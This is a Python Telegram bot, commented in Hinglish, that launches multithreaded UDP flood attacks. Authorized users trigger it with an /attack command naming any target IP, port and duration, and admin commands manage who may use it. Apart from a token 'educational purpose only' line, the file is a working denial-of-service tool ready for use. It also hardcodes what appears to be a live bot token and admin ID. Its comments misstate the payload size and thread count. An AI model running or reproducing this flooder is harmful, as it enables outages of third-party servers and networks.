
import telebot
import socket
import threading
import time
import random
import os
from datetime import datetime

# ============================================
# 🔴 YAHAN APNI DETAILS DALO - ADMIN PANEL
# ============================================
BOT_TOKEN = "8596206650:AAGBWbIYrOO7WzGjH9uFD2RXJviHMzKk4tc"  # <-- YAHAN APNA BOT TOKEN DALO

# ============================================
# ✅ AUTHORIZED USERS KI ID YAHAN ADD KARO
# ✅ JITNE CHAHO UTNE USERS ADD KAR SAKTE HO
# ============================================
AUTHORIZED_USERS = [
    "7740838231",  # <-- YAHAN APNI ID DALO (ADMIN)
    "123456789",   # <-- YAHAN DOOSRE USER KI ID DALO
    "987654321",   # <-- AUR JITNE CHAHO ADD KARO
    # "user_id_4",  # Is tarah add karte jao
    # "user_id_5",
]
# ============================================

bot = telebot.TeleBot(BOT_TOKEN)
active_attacks = {}

class UDPAttack:
    """UDP Attack Class"""
    
    def __init__(self, target_ip, target_port, duration, threads=200):
        self.target_ip = target_ip
        self.target_port = target_port
        self.duration = duration  # 1-300 seconds
        self.threads = threads
        self.packet_count = 0
        self.running = False
        
    def flood(self):
        """UDP flood attack"""
        client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        data = random._urandom(1000024)  # 1KB data
        
        while self.running:
            try:
                client.sendto(data, (self.target_ip, self.target_port))
                self.packet_count += 1
            except:
                pass
        client.close()
    
    def start(self):
        """Attack shuru karo"""
        self.running = True
        self.packet_count = 0
        
        # Threads start karo
        for _ in range(self.threads):
            thread = threading.Thread(target=self.flood)
            thread.daemon = True
            thread.start()
        
        # Duration ke hisaab se chalao (1-300 seconds)
        time.sleep(self.duration)
        self.running = False
        return self.packet_count

# Check if user is authorized
def is_authorized(user_id):
    return str(user_id) in AUTHORIZED_USERS

@bot.message_handler(commands=['start', 'help'])
def send_welcome(message):
    user_id = str(message.from_user.id)
    
    if not is_authorized(user_id):
        bot.reply_to(message, "❌ Aap authorized user nahi hain! Admin se baat karein.")
        return
    
    welcome = """
🔥 *UDP ATTACK BOT* 🔥
*Educational Purpose Only*
*Time Range: 1-300 Seconds*

*Commands:*

⚡ /attack <IP> <PORT> <TIME> - Attack shuru karo (1-300 sec)
📊 /status - Attack status dekho
⏹️ /stop - Attack rok do

*Example:* `/attack 127.0.0.1 9999 60`

⚠️ *Sirf apne servers par test karo!*
    """
    bot.reply_to(message, welcome, parse_mode="Markdown")

@bot.message_handler(commands=['attack'])
def handle_attack(message):
    user_id = str(message.from_user.id)
    
    # Authorization check
    if not is_authorized(user_id):
        bot.reply_to(message, "❌ Aap authorized user nahi hain!")
        return
    
    try:
        parts = message.text.split()
        
        if len(parts) != 4:
            bot.reply_to(message, "❌ Usage: /attack <IP> <PORT> <TIME>\nExample: /attack 127.0.0.1 9999 60")
            return
        
        ip = parts[1]
        port = int(parts[2])
        duration = int(parts[3])
        
        # Time validation - 1 to 300 seconds
        if duration < 1 or duration > 300:
            bot.reply_to(message, "⚠️ Time 1 se 300 seconds ke beech hona chahiye!")
            return
        
        # Port validation
        if port < 1 or port > 65535:
            bot.reply_to(message, "❌ Port 1-65535 ke beech hona chahiye")
            return
        
        # Check if attack already running
        if user_id in active_attacks:
            bot.reply_to(message, "⚠️ Pehle se attack chal raha hai! /stop karo pehle.")
            return
        
        # Confirmation
        bot.reply_to(message, f"""
🚀 *ATTACK STARTED*
━━━━━━━━━━━━━━━
🎯 Target: `{ip}:{port}`
⏱️ Time: {duration} seconds
🧵 Threads: 2000

Attack chal raha hai...
        """, parse_mode="Markdown")
        
        # Attack create karo
        attacker = UDPAttack(ip, port, duration, threads=200)
        
        active_attacks[user_id] = {
            'attacker': attacker,
            'target': f"{ip}:{port}",
            'duration': duration,
            'start_time': time.time()
        }
        
        # Background mein attack chalao
        def run_attack():
            packets = attacker.start()
            
            # Attack complete
            if user_id in active_attacks:
                del active_attacks[user_id]
                bot.send_message(user_id, f"""
✅ *ATTACK COMPLETE*
━━━━━━━━━━━━━━━
🎯 Target: `{ip}:{port}`
⏱️ Time: {duration}s
📦 Packets: {packets:,}

✅ Done!
                """, parse_mode="Markdown")
        
        thread = threading.Thread(target=run_attack)
        thread.daemon = True
        thread.start()
        
    except ValueError:
        bot.reply_to(message, "❌ Galat number format!")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

@bot.message_handler(commands=['status'])
def check_status(message):
    user_id = str(message.from_user.id)
    
    if not is_authorized(user_id):
        bot.reply_to(message, "❌ Aap authorized user nahi hain!")
        return
    
    if user_id in active_attacks:
        attack = active_attacks[user_id]
        elapsed = time.time() - attack['start_time']
        remaining = attack['duration'] - elapsed
        
        if remaining < 0:
            remaining = 0
        
        status = f"""
📊 *ATTACK STATUS*
━━━━━━━━━━━━━━━
🎯 Target: `{attack['target']}`
⏱️ Elapsed: {elapsed:.0f}/{attack['duration']}s
⌛ Remaining: {remaining:.0f}s
📦 Packets: {attack['attacker'].packet_count:,}

⚡ Attack chal raha hai...
        """
        bot.reply_to(message, status, parse_mode="Markdown")
    else:
        bot.reply_to(message, "📊 Koi attack nahi chal raha")

@bot.message_handler(commands=['stop'])
def stop_attack(message):
    user_id = str(message.from_user.id)
    
    if not is_authorized(user_id):
        bot.reply_to(message, "❌ Aap authorized user nahi hain!")
        return
    
    if user_id in active_attacks:
        active_attacks[user_id]['attacker'].running = False
        del active_attacks[user_id]
        bot.reply_to(message, "⏹️ Attack rok diya gaya!")
    else:
        bot.reply_to(message, "❌ Koi attack chal raha nahi hai")

@bot.message_handler(commands=['users'])
def show_users(message):
    """Sirf admin users ki list dekh sakta hai"""
    user_id = str(message.from_user.id)
    
    # Sirf admin (pehli ID) ye command use kar sakta hai
    if user_id != AUTHORIZED_USERS[0]:
        bot.reply_to(message, "❌ Sirf admin ye command use kar sakta hai!")
        return
    
    users_list = "📋 *AUTHORIZED USERS*\n━━━━━━━━━━━━━━━\n"
    for i, uid in enumerate(AUTHORIZED_USERS, 1):
        users_list += f"{i}. `{uid}`\n"
    
    bot.reply_to(message, users_list, parse_mode="Markdown")

@bot.message_handler(commands=['adduser'])
def add_user(message):
    """Sirf admin naya user add kar sakta hai"""
    user_id = str(message.from_user.id)
    
    # Sirf admin (pehli ID) ye command use kar sakta hai
    if user_id != AUTHORIZED_USERS[0]:
        bot.reply_to(message, "❌ Sirf admin ye command use kar sakta hai!")
        return
    
    try:
        parts = message.text.split()
        if len(parts) != 2:
            bot.reply_to(message, "❌ Usage: /adduser <user_id>\nExample: /adduser 123456789")
            return
        
        new_user = parts[1]
        
        if new_user in AUTHORIZED_USERS:
            bot.reply_to(message, "❌ Yeh user already authorized hai!")
            return
        
        AUTHORIZED_USERS.append(new_user)
        bot.reply_to(message, f"✅ User `{new_user}` authorized kar diya gaya!", parse_mode="Markdown")
        
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

@bot.message_handler(commands=['removeuser'])
def remove_user(message):
    """Sirf admin user hata sakta hai"""
    user_id = str(message.from_user.id)
    
    # Sirf admin (pehli ID) ye command use kar sakta hai
    if user_id != AUTHORIZED_USERS[0]:
        bot.reply_to(message, "❌ Sirf admin ye command use kar sakta hai!")
        return
    
    try:
        parts = message.text.split()
        if len(parts) != 2:
            bot.reply_to(message, "❌ Usage: /removeuser <user_id>\nExample: /removeuser 123456789")
            return
        
        remove_id = parts[1]
        
        if remove_id not in AUTHORIZED_USERS:
            bot.reply_to(message, "❌ Yeh user authorized list mein nahi hai!")
            return
        
        if remove_id == AUTHORIZED_USERS[0]:
            bot.reply_to(message, "❌ Admin ko nahi hata sakte!")
            return
        
        AUTHORIZED_USERS.remove(remove_id)
        bot.reply_to(message, f"✅ User `{remove_id}` remove kar diya gaya!", parse_mode="Markdown")
        
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

# Handle unknown commands
@bot.message_handler(func=lambda message: True)
def handle_unknown(message):
    user_id = str(message.from_user.id)
    
    if not is_authorized(user_id):
        bot.reply_to(message, "❌ Aap authorized user nahi hain!")
        return
    
    bot.reply_to(message, "❓ Unknown command. Type /start for help.")

# ============================================
# 🚀 BOT START KARO
# ============================================

if __name__ == "__main__":
    print("="*60)
    print("🤖 UDP ATTACK BOT - AUTHORIZED USERS ONLY")
    print("="*60)
    print(f"✅ Bot Token: {BOT_TOKEN[:10]}...")
    print(f"✅ Authorized Users: {len(AUTHORIZED_USERS)}")
    print(f"✅ Admin ID: {AUTHORIZED_USERS[0]}")
    print("="*60)
    print("\n📌 AUTHORIZED USERS LIST:")
    for i, uid in enumerate(AUTHORIZED_USERS, 1):
        print(f"   {i}. {uid}")
    print("="*60)
    print("\n🚀 Bot is running... Press Ctrl+C to stop\n")
    print("📌 ADMIN COMMANDS:")
    print("   /users - Saari authorized users dekho")
    print("   /adduser 123456789 - Naya user add karo")
    print("   /removeuser 123456789 - User hatao")
    print("="*60)
    
    try:
        bot.polling(none_stop=True, interval=0, timeout=60)
    except KeyboardInterrupt:
        print("\n👋 Bot stopped by user")
    except Exception as e:
        print(f"\n❌ Error: {e}")